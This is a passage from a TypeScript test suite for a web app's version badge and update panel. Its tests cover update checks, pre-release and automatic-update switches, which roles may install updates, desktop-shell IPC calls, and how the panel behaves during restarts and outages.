    expect(await screen.findByText(i18n.t('dashboard.desktopRemoteUpdateLocalRequest', { target: '10.0.0' }))).toBeTruthy();
    await vi.waitFor(() => expect(api.getVersion).toHaveBeenCalledOnce());
    expect((screen.getByRole('button', { name: i18n.t('update.action.check') }) as HTMLButtonElement).disabled).toBe(true);
    if (settlement === 'ignore') {
      fireEvent.click(screen.getByRole('button', { name: i18n.t('dashboard.desktopRemoteUpdateIgnore') }));
      await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_remote_decline'));
      await vi.waitFor(() => expect(screen.queryByRole('dialog')).toBeNull());
      fireEvent.click(screen.getByTitle('v9.9.9'));
    } else {
      await vi.waitFor(() => expect(transformCallback).toHaveBeenCalledOnce());
      state = { ...state, remoteRequest: { ...state.remoteRequest!, phase: 'expired' } };
      act(() => transformCallback.mock.calls[0][0]({ payload: state }));
    }
    expect(desktopInvoke).not.toHaveBeenCalledWith('desktop_update_skip');
    expect(desktopInvoke).not.toHaveBeenCalledWith('desktop_update_check');
    const refresh = screen.getByRole('button', { name: i18n.t('update.action.check') });
    expect((refresh as HTMLButtonElement).disabled).toBe(false);
    fireEvent.click(refresh);
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_check'));
  });

  it('updates the Runtime on one click for a Member, with no confirmation step', async () => {
    authorization.capabilities.is_instance_owner = false;
    api.getVersion.mockResolvedValue({ current: '9.9.9', latest: '10.0.0', has_update: true });
    let finish!: (result: UpgradeResult) => void;
    api.doUpgrade.mockImplementationOnce(() => new Promise((resolve) => { finish = resolve; }));
    await openBrowserPopup('v9.9.9');
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    expect(api.doUpgrade).toHaveBeenCalledExactlyOnceWith({ confirmInterrupt: true, targetVersion: '10.0.0' });
    // The version popover stays the only dialog and shows the request in flight.
    expect(screen.getAllByRole('dialog')).toHaveLength(1);
    expect(screen.getByText(i18n.t('update.status.installing'))).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    await act(async () => finish({ ok: true, message: 'Upgrade successful', output: null, restarting: false }));
    expect(await screen.findByText(i18n.t('update.status.updatedTo', { version: '10.0.0' }))).toBeTruthy();
    expect(api.doUpgrade).toHaveBeenCalledOnce();
    expect(api.requestDesktopUpdate).not.toHaveBeenCalled();
  });

  it.each(['editor', 'viewer'])('withholds pure-Web upgrade and config reads from %s', async () => {
    authorization.capabilities.can_manage_instance = false;
    api.getVersion.mockResolvedValue({ current: '9.9.9', latest: '10.0.0', has_update: true });
    await openBrowserPopup('v9.9.9');
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    expect(api.getConfig).not.toHaveBeenCalled();
  });
});

describe('pre-release updates', () => {
  const prereleaseSwitch = () => screen.findByRole('switch', { name: i18n.t('update.setting.prereleases') });

  it('saves the Runtime setting, rechecks, and offers the release candidate with its notes', async () => {
    api.getConfig.mockResolvedValueOnce({ update: { auto_update: true, prereleases: false } });
    api.getVersion.mockResolvedValueOnce({ current: '3.2.5', latest: '3.2.5', has_update: false });
    await openBrowserPopup('v3.2.5');
    const toggle = await prereleaseSwitch();
    expect(toggle.getAttribute('aria-checked')).toBe('false');

    api.getVersion.mockResolvedValueOnce({ current: '3.2.5', latest: '3.2.6rc2', has_update: true });
    fireEvent.click(toggle);
    await vi.waitFor(() => expect(api.mutateConfig).toHaveBeenCalledWith([
      { kind: 'set', path: ['update', 'prereleases'], value: true },
    ]));
    await vi.waitFor(() => expect(api.getVersion).toHaveBeenLastCalledWith({ cache: false }));
    expect(await screen.findByText(i18n.t('dashboard.prereleaseBadge'))).toBeTruthy();
    const notes = screen.getByRole('link', { name: i18n.t('dashboard.releaseNotesFor', { version: '3.2.6rc2' }) });
    expect(notes.getAttribute('href')).toBe('https://github.com/avibe-bot/avibe/releases/tag/gh-v3.2.6rc2');
    expect((await prereleaseSwitch()).getAttribute('aria-checked')).toBe('true');
    expect(screen.getByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();
  });

  it('names the older stable release while running a pre-release with the switch off', async () => {
    api.getVersion.mockResolvedValueOnce({ current: '3.2.6rc2', latest: '3.2.5', has_update: false });
    await openBrowserPopup('v3.2.6rc2');
    expect(await screen.findByText(i18n.t('dashboard.awaitingStableRelease'))).toBeTruthy();
    expect(screen.getByText(i18n.t('update.row.latestStable'))).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.status.current'))).toBeNull();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
  });

  it('sets the desktop app channel in the shell instead of the Runtime config', async () => {
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') {
        return { phase: 'current', latest: '3.2.5', channel: 'stable', prereleases: false, skippedVersion: null, interactive: false };
      }
      return defaultDesktopInvoke(command);
    });
    renderInShell('3.2.5', '3.2.5', null, true);
    fireEvent.click(await screen.findByTitle('v3.2.5'));
    fireEvent.click(await prereleaseSwitch());
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_prereleases_set', { enabled: true }));
    expect(api.mutateConfig).not.toHaveBeenCalled();
  });

  it('hides the switch under a desktop shell that predates it', async () => {
    renderInShell('3.2.2-rc.13', '3.2.2rc13', '3.2.3', true);
    fireEvent.click(await screen.findByTitle('v3.2.2-rc.13'));
    expect(await screen.findByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();
    expect(screen.queryByRole('switch', { name: i18n.t('update.setting.prereleases') })).toBeNull();
  });
});

// ui/design: update/panel — the same check and switches on every surface, sent to the host's updater.
describe('one panel on a desktop-managed host', () => {
  const hostWith = (extra: Partial<VersionInfo> = {}): VersionInfo => ({
    current: '3.2.6', latest: null, has_update: false, error: null, managed_by: 'desktop',
    phase: 'current', desktop_version: '3.2.6', prereleases: false, auto_update: false,
    checked_at: '2026-11-13T07:00:00Z', host_actions: ['check', 'prereleases', 'auto_update', 'install'],
    control_request: null, ...extra,
  });
  const control = (action: 'check' | 'auto_update', phase: 'checking' | 'completed', enabled: boolean | null = null) => ({
    request_id: 'control-1', action, enabled, phase, error_code: null, updated_at: '2026-11-13T07:05:00Z',
  });

  it('makes the host check, and shows its answer when the receipt settles', async () => {
    api.getVersion.mockResolvedValue(hostWith());
    await openBrowserPopup('v3.2.6');
    api.getVersion.mockResolvedValue(hostWith({ phase: 'checking', control_request: control('check', 'checking') }));
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    expect(api.requestUpdateControl).toHaveBeenCalledExactlyOnceWith('check', undefined);
    expect(await screen.findByText(i18n.t('update.status.checking'))).toBeTruthy();
    api.getVersion.mockResolvedValue(hostWith({
      phase: 'available', latest: '3.2.7', has_update: true, checked_at: '2026-11-13T07:06:00Z',
      control_request: control('check', 'completed'),
    }));
    expect(await screen.findByText(i18n.t('update.status.available'), undefined, { timeout: 4000 })).toBeTruthy();
    expect(screen.getByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();
  });

  it('changes the host\'s automatic updates from the browser', async () => {
    api.getVersion.mockResolvedValue(hostWith());
    await openBrowserPopup('v3.2.6');
    fireEvent.click(screen.getByRole('switch', { name: i18n.t('update.setting.autoUpdate') }));
    expect(api.requestUpdateControl).toHaveBeenCalledExactlyOnceWith('auto_update', true);
    expect(api.mutateConfig).not.toHaveBeenCalled();
  });

  it('retries a check that never reached the host as a check, never as an install', async () => {
    api.getVersion.mockResolvedValue(hostWith({ phase: 'available', latest: '3.2.7', has_update: true }));
    api.requestUpdateControl.mockRejectedValueOnce(new Error('offline'));
    await openBrowserPopup('v3.2.6');
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    expect(await screen.findByText(i18n.t('update.status.checkFailed'))).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.retry') }));
    await vi.waitFor(() => expect(api.requestUpdateControl).toHaveBeenCalledTimes(2));
    expect(api.requestUpdateControl).toHaveBeenLastCalledWith('check', undefined);
    expect(api.requestDesktopUpdate).not.toHaveBeenCalled();
  });

  it('leaves an unanswered check retryable once its wait runs out', async () => {
    api.getVersion.mockResolvedValue(hostWith());
    vi.useFakeTimers();
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(() => vi.advanceTimersByTimeAsync(0));
    fireEvent.click(screen.getByTitle('v3.2.6'));
    await act(() => vi.advanceTimersByTimeAsync(0));
    api.getVersion.mockRejectedValue(new Error('offline'));
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    await act(() => vi.advanceTimersByTimeAsync(0));
    expect(screen.getByText(i18n.t('update.status.checking'))).toBeTruthy();
    await act(() => vi.advanceTimersByTimeAsync(125_000));
    expect(screen.getByText(i18n.t('update.status.checkFailed'))).toBeTruthy();
    expect((screen.getByRole('button', { name: i18n.t('update.action.retry') }) as HTMLButtonElement).disabled).toBe(false);
  });

  it('puts a setting back and says the desktop app did not answer when the host cannot take it', async () => {
    api.getVersion.mockResolvedValue(hostWith());
    let answer!: (result: UpdateControlResult) => void;
    api.requestUpdateControl.mockImplementationOnce(() => new Promise((resolve) => { answer = resolve; }));
    await openBrowserPopup('v3.2.6');
    const auto = screen.getByRole('switch', { name: i18n.t('update.setting.autoUpdate') });
    fireEvent.click(auto);
    // Shown at once while the host has ten seconds to acknowledge.
    expect(auto.getAttribute('aria-checked')).toBe('true');
    await act(async () => answer({ ok: false, error: 'desktop_shell_unavailable' }));
    expect(screen.getByText(i18n.t('update.failure.unreachable.title'))).toBeTruthy();
    expect(screen.getByRole('switch', { name: i18n.t('update.setting.autoUpdate') }).getAttribute('aria-checked')).toBe('false');
    expect(api.requestDesktopUpdate).not.toHaveBeenCalled();
  });

  it('follows a check another page asked for until the host answers it', async () => {
    api.getVersion.mockResolvedValue(hostWith({ phase: 'checking', control_request: control('check', 'checking') }));
    await openBrowserPopup('v3.2.6');
    expect(screen.getByText(i18n.t('update.status.checking'))).toBeTruthy();
    api.getVersion.mockResolvedValue(hostWith({
      phase: 'available', latest: '3.2.7', has_update: true, checked_at: '2026-11-13T07:06:00Z',
      control_request: control('check', 'completed'),
    }));
    expect(await screen.findByText(i18n.t('update.status.available'), undefined, { timeout: 4000 })).toBeTruthy();
    expect(api.requestUpdateControl).not.toHaveBeenCalled();
  });

  it('names a desktop app too old to take these, and still offers its install', async () => {
    api.getVersion.mockResolvedValue(hostWith({ phase: 'available', latest: '3.2.7', has_update: true, host_actions: undefined, auto_update: null }));
    await openBrowserPopup('v3.2.6');
    expect(screen.getByText(i18n.t('update.legacyHost'))).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.check') })).toBeNull();
    expect((screen.getByRole('switch', { name: i18n.t('update.setting.prereleases') }) as HTMLButtonElement).disabled).toBe(true);
    expect((screen.getByRole('switch', { name: i18n.t('update.setting.autoUpdate') }) as HTMLButtonElement).disabled).toBe(true);
    expect(screen.getByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();
  });

  it('keeps members to reading the same panel', async () => {
    authorization.capabilities.can_manage_instance = false;
    api.getVersion.mockResolvedValue(hostWith());
    await openBrowserPopup('v3.2.6');
    expect((screen.getByRole('switch', { name: i18n.t('update.setting.autoUpdate') }) as HTMLButtonElement).disabled).toBe(true);
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    expect(api.requestUpdateControl).not.toHaveBeenCalled();
  });

  it('sets the desktop app\'s own automatic updates over its IPC', async () => {
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') {
        return {
          phase: 'current', latest: null, channel: 'stable', prereleases: false, autoUpdate: false,
          hostActions: ['check', 'prereleases', 'auto_update'], skippedVersion: null, interactive: false,
        };
      }
      return defaultDesktopInvoke(command);
    });
    renderInShell('3.2.6', '3.2.6', null, true);
    fireEvent.click(await screen.findByTitle('v3.2.6'));
    fireEvent.click(await screen.findByRole('switch', { name: i18n.t('update.setting.autoUpdate') }));
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_auto_update_set', { enabled: true }));
    expect(screen.queryByText(i18n.t('update.legacyHost'))).toBeNull();
    expect(api.requestUpdateControl).not.toHaveBeenCalled();
  });
});

// ui/design: update/instance-and-app. The owner updated this computer's desktop app while meaning to update
// the instance whose name the version stood beside.
describe("another computer's instance in the desktop app", () => {
  const remote = { ...localCompletion, connection: { ...localCompletion.connection, status: 'remote_connected',
    committed: { kind: 'remote', name: 'alex', instance_id: 'alex', canonical_origin: 'https://alex.example' } } };

  it('draws nothing at desktop width, where the bottom row carries the chip and this badge is only kept mounted', async () => {
    vi.stubGlobal('__AVIBE_DESKTOP_CLIENT_VERSION__', 1);
    vi.stubGlobal('__AVIBE_DESKTOP_CLIENT_STATE__', remote);
    api.getVersion.mockResolvedValue({ current: '3.2.8rc2', latest: '3.2.8rc4', has_update: true });
    renderInShell('3.2.8-rc.4', '3.2.8rc2', null, true);
    await act(async () => {});
    expect(document.querySelector('[data-version-chip]')).toBeNull();
  });

  it("shows the instance's own version under its name and leaves the panel to the shell", async () => {
    // A narrow window: the sidebar and its bottom row are gone, and the Settings header's badge is what is left.
    viewport.desktop = false;
    vi.stubGlobal('__AVIBE_DESKTOP_CLIENT_VERSION__', 1);
    vi.stubGlobal('__AVIBE_DESKTOP_CLIENT_STATE__', remote);
    api.getVersion.mockResolvedValue({ current: '3.2.8rc2', latest: '3.2.8rc4', has_update: true });
    renderInShell('3.2.8-rc.4', '3.2.8rc2', null, true);
    // Not the app's 3.2.8rc4, and named: no version is shown without saying whose it is.
    const chip = await screen.findByRole('button', { name: i18n.t('desktopClient.instanceVersion', { name: 'alex', version: 'v3.2.8rc2' }) });
    expect(screen.queryByText(/3\.2\.8-?rc\.?4/)).toBeNull();
    fireEvent.click(chip);
    // The page asks the shell for the panel and opens none of its own; it has no way to install anything here.
    expect(presented).toHaveBeenCalledExactlyOnceWith('updates', undefined, expect.anything());
    expect(screen.queryByRole('dialog')).toBeNull();
    expect(desktopInvoke.mock.calls.filter(([command]) => String(command).startsWith('desktop_update_'))).toEqual([]);
    expect(api.doUpgrade).not.toHaveBeenCalled();
    expect(api.requestDesktopUpdate).not.toHaveBeenCalled();
  });
});

describe('an install the standalone Runtime reports', () => {
  it.each([
    ['installing', 'update.status.installing'],
    ['restarting', 'update.status.restarting'],
  ] as const)('shows a %s install started elsewhere as running, with no Update to click', async (phase, copy) => {
    api.getVersion.mockResolvedValue({
      current: '9.9.9', latest: '10.0.0', has_update: true,
      install: { phase, target: '10.0.0', started_at: '2026-11-20T07:03:17Z' },
    });
    await openBrowserPopup('v9.9.9');
    expect(await screen.findByText(i18n.t(copy))).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    expect(api.doUpgrade).not.toHaveBeenCalled();
  });
});

describe('a silent release on a standalone Runtime', () => {
  // Unprompted reads offer announced releases only; a manager's own check also finds a silent one.
  it("keeps the offer a manager's check found over later unprompted reads, and installs exactly that version", async () => {
    api.getVersion.mockResolvedValue({ current: '3.2.7', latest: '3.2.7', has_update: false });
    await openBrowserPopup('v3.2.7');
    const checkButton = await screen.findByRole('button', { name: i18n.t('update.action.check') });
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();

    api.requestUpdateControl.mockResolvedValueOnce({
      ok: true, snapshot: { current: '3.2.7', latest: '3.2.8rc1', has_update: true, error: null },
    });
    fireEvent.click(checkButton);
    await vi.waitFor(() => expect(api.requestUpdateControl).toHaveBeenCalledWith('check'));
    expect(await screen.findByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();

    // A later unprompted read (the window coming back to the front) does not take the offer away.
    // Flush post-check passive effects so useReadOnReturn has re-attached its focus listener,
    // then await the background read promise chain and its React commit before clicking Update.
    await act(async () => {});
    await act(async () => {
      window.dispatchEvent(new Event('focus'));
      document.dispatchEvent(new Event('visibilitychange'));
    });
    expect(api.getVersion).toHaveBeenCalledWith({ cache: false, background: true });
    let finish!: (result: UpgradeResult) => void;
    api.doUpgrade.mockImplementationOnce(() => new Promise((resolve) => { finish = resolve; }));
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    expect(api.doUpgrade).toHaveBeenCalledExactlyOnceWith({ confirmInterrupt: true, targetVersion: '3.2.8rc1' });
    await act(async () => finish({ ok: true, message: 'Upgrade successful', output: null, restarting: false }));
  });

  const quiet = { current: '3.2.8rc1', latest: '3.2.7', has_update: false, error: null, prereleases: true };
  const unread: UpdateControlResult = { ok: false, error: 'update_check_failed' };

  it.each([
    ['could not read the list', () => api.requestUpdateControl.mockResolvedValueOnce(unread)],
    // Through the tunnel the edge answers a 502 with a page of its own, and a phone may be offline.
    ['never got an answer', () => api.requestUpdateControl.mockRejectedValueOnce(new Error('offline'))],
  ])('never calls it the latest version when the check %s, until a check can', async (_case, fails) => {
    api.getVersion.mockResolvedValue(quiet);
    await openBrowserPopup('v3.2.8rc1');
    fails();
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.check') }));
    expect(await screen.findByText(i18n.t('update.status.checkFailed'))).toBeTruthy();
    // A later unprompted read knows nothing of the list, and does not turn that into "up to date".
    await act(async () => {});
    await act(async () => { window.dispatchEvent(new Event('focus')); });
    expect(api.getVersion).toHaveBeenCalledWith({ cache: false, background: true });
    expect(screen.getByText(i18n.t('update.status.checkFailed'))).toBeTruthy();

    api.requestUpdateControl.mockResolvedValueOnce({ ok: true, snapshot: quiet });
    fireEvent.click(screen.getAllByRole('button', { name: i18n.t('update.action.check') })[0]);
    await vi.waitFor(() => expect(screen.queryByText(i18n.t('update.status.checkFailed'))).toBeNull());
  });

  it.each([
    ['was answered', () => api.requestUpdateControl.mockResolvedValueOnce(unread)],
    ['was lost', () => api.requestUpdateControl.mockRejectedValueOnce(new Error('offline'))],
  ])('says so as well when previews were just switched on and the check that follows %s', async (_case, fails) => {
    const stable = { ...quiet, current: '3.2.7', prereleases: false };
    api.getVersion.mockResolvedValue(stable);
    await openBrowserPopup('v3.2.7');
    const previews = await screen.findByRole('switch', { name: i18n.t('update.setting.prereleases') }) as HTMLButtonElement;
    await vi.waitFor(() => expect(previews.disabled).toBe(false));
    fails();
    api.getVersion.mockResolvedValue({ ...stable, prereleases: true });
    fireEvent.click(previews);
    expect(await screen.findByText(i18n.t('update.status.checkFailed'))).toBeTruthy();
    await act(async () => {});
    await act(async () => { window.dispatchEvent(new Event('focus')); });
    expect(screen.getByText(i18n.t('update.status.checkFailed'))).toBeTruthy();
  });

  it('keeps an offer on screen when the next check fails', async () => {
    api.getVersion.mockResolvedValue(quiet);
    await openBrowserPopup('v3.2.8rc1');
    api.requestUpdateControl.mockResolvedValueOnce({ ok: true, snapshot: { ...quiet, latest: '3.2.8rc2', has_update: true } });
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.check') }));
    expect(await screen.findByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();

    api.requestUpdateControl.mockResolvedValueOnce(unread);
    fireEvent.click(screen.getAllByRole('button', { name: i18n.t('update.action.check') })[0]);
    await vi.waitFor(() => expect(api.requestUpdateControl).toHaveBeenCalledTimes(2));
    await act(async () => {});
    expect(screen.getByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.status.checkFailed'))).toBeNull();
  });

  it('lets a newer announced release or another running version replace the kept offer', async () => {
    api.getVersion.mockResolvedValue({ current: '3.2.7', latest: '3.2.7', has_update: false });
    await openBrowserPopup('v3.2.7');
    const checkButton = await screen.findByRole('button', { name: i18n.t('update.action.check') });
    api.requestUpdateControl.mockResolvedValueOnce({
      ok: true, snapshot: { current: '3.2.7', latest: '3.2.8rc1', has_update: true, error: null },
    });
    fireEvent.click(checkButton);
    expect(await screen.findByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();

    // A newer announced release, read unprompted, is the one offered.
    api.getVersion.mockResolvedValue({ current: '3.2.7', latest: '3.2.9', has_update: true });
    // Flush post-check passive effects so useReadOnReturn has re-attached its focus listener,
    // then await the background read's commit and the replaced offer in the DOM before clicking Update.
    await act(async () => {});
    await act(async () => { window.dispatchEvent(new Event('focus')); });
    expect(api.getVersion).toHaveBeenCalledWith({ cache: false, background: true });
    expect(await screen.findByText('3.2.9')).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    expect(api.doUpgrade).toHaveBeenLastCalledWith({ confirmInterrupt: true, targetVersion: '3.2.9' });
  });

  it('shows no offer to a member, whose reads are all unprompted', async () => {
    authorization.capabilities.can_manage_instance = false;
    api.getVersion.mockResolvedValue({ current: '3.2.7', latest: '3.2.7', has_update: false });
    await openBrowserPopup('v3.2.7');
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.check') }));
    await vi.waitFor(() => expect(api.getVersion).toHaveBeenCalledWith({ cache: false }));
    expect(api.requestUpdateControl).not.toHaveBeenCalled();
  });
});

describe('host-started desktop update discovery and follow', () => {
  const startedAt = '2026-11-20T07:03:17Z';
  const managedHost = (extra: Partial<VersionInfo> = {}): VersionInfo => ({
    current: '3.2.6', latest: '3.2.7', has_update: true, error: null, managed_by: 'desktop',
    phase: 'available', desktop_version: '3.2.6', prereleases: false, auto_update: false,
    checked_at: '2026-11-20T07:00:00Z',
    host_actions: ['check', 'prereleases', 'auto_update', 'install'],
    remote_request: {
      request_id: 'old-remote-1', target: '3.2.7', phase: 'failed', progress: null,
      error_code: 'install_failed', updated_at: '2026-11-20T06:30:00Z',
    },
    control_request: null,
    install: null,
    ...extra,
  });

  it.each([true, false])('discovers a host-started install without a click, follows through outage, and reconciles on recovery (can_manage=%s)', async (canManage) => {
    authorization.capabilities.can_manage_instance = canManage;
    const reload = vi.fn();
    vi.stubGlobal('location', { ...window.location, reload });
    vi.useFakeTimers();
    api.getVersion.mockResolvedValue(managedHost());

    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    const trigger = screen.getByTitle('v3.2.6');
    expect(trigger.querySelector('.animate-spin')).toBeNull();
    expect(trigger.querySelector('.animate-pulse')).toBeTruthy();

    // Hidden tab pauses foreground idle polling.
    Object.defineProperty(document, 'visibilityState', { value: 'hidden', configurable: true });
    await act(async () => { document.dispatchEvent(new Event('visibilitychange')); });
    const hiddenCalls = api.getVersion.mock.calls.length;
    await act(async () => { await vi.advanceTimersByTimeAsync(30_000); });
    expect(api.getVersion).toHaveBeenCalledTimes(hiddenCalls);

    // Return to foreground; then host starts an install locally.
    Object.defineProperty(document, 'visibilityState', { value: 'visible', configurable: true });
    await act(async () => { document.dispatchEvent(new Event('visibilitychange')); await vi.advanceTimersByTimeAsync(0); });
    api.getVersion.mockResolvedValue(managedHost({
      install: { phase: 'installing', target: '3.2.7', started_at: startedAt },
    }));
    await act(async () => { await vi.advanceTimersByTimeAsync(15_000); });

    // Already-mounted badge shows the spinner with no click and no mutating request.
    expect(trigger.querySelector('.animate-spin')).toBeTruthy();
    expect(trigger.querySelector('.animate-pulse')).toBeNull();
    expect(api.requestUpdateControl).not.toHaveBeenCalled();
    expect(api.requestDesktopUpdate).not.toHaveBeenCalled();
    expect(api.doUpgrade).not.toHaveBeenCalled();
    expect(api.mutateConfig).not.toHaveBeenCalled();

    // Open popover: shows Installing, no actionable Update button, disabled Check and switches, no member update hint.
    fireEvent.click(trigger);
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    expect(screen.getByText(i18n.t('update.status.installing'))).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.retry') })).toBeNull();
    expect(screen.queryByText(i18n.t('dashboard.desktopManagedUpdateMemberHint'))).toBeNull();
    expect((screen.getByRole('button', { name: i18n.t('update.action.check') }) as HTMLButtonElement).disabled).toBe(true);
    expect((screen.getByRole('switch', { name: i18n.t('update.setting.prereleases') }) as HTMLButtonElement).disabled).toBe(true);
    expect((screen.getByRole('switch', { name: i18n.t('update.setting.autoUpdate') }) as HTMLButtonElement).disabled).toBe(true);

    // Transitions to Restarting, then restart outage: keeps running indication within reconnect window.
    api.getVersion.mockResolvedValue(managedHost({
      install: { phase: 'restarting', target: '3.2.7', started_at: startedAt },
    }));
    await act(async () => { await vi.advanceTimersByTimeAsync(3000); });
    expect(screen.getByText(i18n.t('update.status.restartingHost'))).toBeTruthy();

    api.getVersion.mockRejectedValue(new Error('offline'));
    await act(async () => { await vi.advanceTimersByTimeAsync(60_000); });
    expect(screen.getByText(i18n.t('update.status.restartingHost'))).toBeTruthy();
    expect(trigger.querySelector('.animate-spin')).toBeTruthy();
    expect(reload).not.toHaveBeenCalled();

    // Recovery on rollback (same version, offer still available): reconciles cleanly without reload.
    api.getVersion.mockResolvedValue(managedHost({ install: null, remote_request: null }));
    await act(async () => { await vi.advanceTimersByTimeAsync(3000); });
    expect(trigger.querySelector('.animate-spin')).toBeNull();
    expect(screen.getByText(i18n.t('update.status.available'))).toBeTruthy();
    expect(Boolean(screen.queryByRole('button', { name: i18n.t('update.action.update') }))).toBe(canManage);
    expect(reload).not.toHaveBeenCalled();
    expect(api.requestUpdateControl).not.toHaveBeenCalled();
    expect(api.requestDesktopUpdate).not.toHaveBeenCalled();
  });

  it('rereads on popover open when stale, coalesces concurrent reads, and reloads on version change after recovery', async () => {
    const reload = vi.fn();
    vi.stubGlobal('location', { ...window.location, reload });
    vi.useFakeTimers();
    api.getVersion.mockResolvedValueOnce(managedHost({ remote_request: null }));

    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    expect(api.getVersion).toHaveBeenCalledTimes(1);

    // After >5s, opening the popover and focusing concurrently coalesce into one GET /api/version read.
    let resolveRead!: (value: VersionInfo) => void;
    api.getVersion.mockImplementationOnce(() => new Promise((resolve) => { resolveRead = resolve; }));
    await act(async () => { await vi.advanceTimersByTimeAsync(6000); });
    fireEvent.click(screen.getByTitle('v3.2.6'));
    await act(async () => { window.dispatchEvent(new Event('focus')); });
    expect(api.getVersion).toHaveBeenCalledTimes(2);
    expect(api.requestUpdateControl).not.toHaveBeenCalled();

    await act(async () => {
      resolveRead(managedHost({ install: { phase: 'restarting', target: '3.2.7', started_at: startedAt } }));
      await vi.advanceTimersByTimeAsync(0);
    });
    expect(screen.getByText(i18n.t('update.status.restartingHost'))).toBeTruthy();

    // Host returns running the new version: reloads the page.
    api.getVersion.mockResolvedValue(managedHost({
      current: '3.2.7', desktop_version: '3.2.7', latest: '3.2.7', has_update: false,
      phase: 'current', remote_request: null, install: null,
    }));
    await act(async () => { await vi.advanceTimersByTimeAsync(3000); });
    expect(reload).toHaveBeenCalledOnce();
  });

  it('bounds an unending restart outage, transitions installing outage to restarting, and recovers via foreground poll without focus', async () => {
    vi.useFakeTimers();
    api.getVersion.mockResolvedValueOnce(managedHost({
      install: { phase: 'installing', target: '3.2.7', started_at: startedAt },
    }));

    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    fireEvent.click(screen.getByTitle('v3.2.6'));
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    expect(screen.getByText(i18n.t('update.status.installing'))).toBeTruthy();

    // Outage while last snapshot said `installing` transitions to restarting, then times out after 120 s.
    api.getVersion.mockRejectedValue(new Error('offline'));
    await act(async () => { await vi.advanceTimersByTimeAsync(3000); });
    expect(screen.getByText(i18n.t('update.status.restartingHost'))).toBeTruthy();

    await act(async () => { await vi.advanceTimersByTimeAsync(125_000); });
    expect(screen.getByText(i18n.t('update.failure.timeout.title'))).toBeTruthy();
    expect(screen.getByTitle('v3.2.6').querySelector('.animate-spin')).toBeNull();
    expect((screen.getByRole('button', { name: i18n.t('update.action.check') }) as HTMLButtonElement).disabled).toBe(false);

    // Host answers on desktop-only version change: the 15 s foreground recovery poll reconciles without focus or click.
    api.getVersion.mockResolvedValue(managedHost({
      current: '3.2.6', desktop_version: '3.2.7', latest: '3.2.7', has_update: false,
      phase: 'current', remote_request: null, install: null,
    }));
    await act(async () => { await vi.advanceTimersByTimeAsync(15_000); });
    expect(screen.getByText(i18n.t('update.status.current'))).toBeTruthy();
    expect(screen.getByTitle('v3.2.7')).toBeTruthy();
  });

  it('keeps following a standalone restart outage past 120 s and reloads when the Runtime answers', async () => {
    const reload = vi.fn();
    vi.stubGlobal('location', { ...window.location, reload });
    vi.useFakeTimers();
    api.getVersion.mockResolvedValueOnce({
      current: '9.9.9', latest: '10.0.0', has_update: true, error: null,
      install: { phase: 'restarting', target: '10.0.0', started_at: startedAt },
    });

    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    const trigger = screen.getByTitle('v9.9.9');
    expect(trigger.querySelector('.animate-spin')).toBeTruthy();

    api.getVersion.mockRejectedValue(new Error('offline'));
    await act(async () => { await vi.advanceTimersByTimeAsync(130_000); });
    expect(trigger.querySelector('.animate-spin')).toBeTruthy();
    expect(reload).not.toHaveBeenCalled();

    api.getVersion.mockResolvedValue({ current: '10.0.0', latest: '10.0.0', has_update: false, error: null });
    await act(async () => { await vi.advanceTimersByTimeAsync(3000); });
    expect(reload).toHaveBeenCalledOnce();
  });

  it('resumes following the same host install when a manager retries Check after a reconnect timeout', async () => {
    vi.useFakeTimers();
    const sameInstall = managedHost({
      install: { phase: 'restarting', target: '3.2.7', started_at: startedAt },
    });
    api.getVersion.mockResolvedValueOnce(sameInstall);

